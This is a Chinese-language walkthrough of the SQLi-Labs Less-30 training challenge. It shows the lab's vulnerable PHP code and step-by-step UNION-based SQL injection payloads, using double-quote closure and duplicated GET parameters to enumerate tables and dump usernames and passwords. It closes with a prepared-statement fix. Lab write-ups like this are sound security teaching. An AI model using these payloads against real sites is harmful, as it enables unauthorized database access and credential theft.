# SQLi-Labs Less-30 双参数双引号注入 通关笔记

> L29 是单引号 + 双参数。
>
> **L30 换成双引号，双参数照样能用。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-30 (Protection with WAF - Double Quotes) |
| 地址 | `http://localhost/sqli-labs/Less-30/` |
| 参数 | GET `id`（可重复） |
| 闭合 | `"` |
| 回显位 | ✅ 有 |

---

## 二、后台代码

```php
$id = $_GET['id'];
$id = '"' .$id. '"';
$sql = "SELECT * FROM users WHERE id=$id LIMIT 0,1";
```

**等价于：**

```sql
SELECT * FROM users WHERE id="$id" LIMIT 0,1
```

**闭合符 = `"`**

**没有任何过滤。**

---

## 三、我的解题步骤

### 步骤 1：确认闭合

```
?id=1
```

**返回 Dumb。**

```
?id=1"
```

**返回空白（报错但页面不打印）。**

```
?id=-1" union select 1,0x41424344,3 -- 
```

**实测：页面出现 `ABCD`。**

**闭合是 `"`。**

### 步骤 2：双参数写法

```
?id=1&id=-1" union select 1,0x41424344,3 -- 
```

**实测：同样出现 `ABCD`。**

**PHP 取了第二个 `id`。**

### 步骤 3：爆库

```
?id=-1" union select 1,database(),3 -- 
```

**返回：**

```
security
```

### 步骤 4：爆表

```
?id=-1" union select 1,group_concat(table_name),3
from information_schema.tables where table_schema=database() -- 
```

**返回：**

```
emails,referers,uagents,users
```

### 步骤 5：爆字段

```
?id=-1" union select 1,group_concat(column_name),3
from information_schema.columns
where table_name='users' and table_schema=database() -- 
```

### 步骤 6：爆数据

```
?id=-1" union select 1,group_concat(username,0x3a,password),3
from users -- 
```

---

## 四、原理分析

### 4.1 和 L29 只差引号

| | L29 | **L30** |
| --- | --- | --- |
| 闭合 | `'` | **`"`** |
| 双参数 | ✅ | ✅ |
| 结果 | 一样 | 一样 |

### 4.2 双参数的作用

```
?id=1&id=<payload>
    ↑        ↑
  WAF 看     PHP 用
```

**真实的 WAF 场景里，这能让"检查的"和"执行的"不是同一个值。**

### 4.3 这一关其实没有真 WAF

**L30 的 PHP 里没有任何过滤代码。**

**"Protection with WAF" 只是个标题——它在模拟"如果 WAF 只看第一个参数"会怎样。**

---

## 五、踩坑

### 坑 1：用单引号

**这关是双引号，`'` 打不进去。**

### 坑 2：`-- ` 后面没空格

**URL 里写 `--+` 或 `--%20`。**

### 坑 3：以为必须双参数

**单参数直接注入也能过。**

---

## 六、防御

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE id=? LIMIT 0,1");
$stmt->bind_param('s', $id);
$stmt->execute();
```

**外加：拒绝数组/重复参数。**

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `"` |
| 双参数 | PHP 取最后一个 |
| 结果 | 普通 union 就能打 |

**一句话**：

> **L30 = L29 换成双引号。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [OWASP: HTTP Parameter Pollution](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/04-Testing_for_HTTP_Parameter_Pollution)
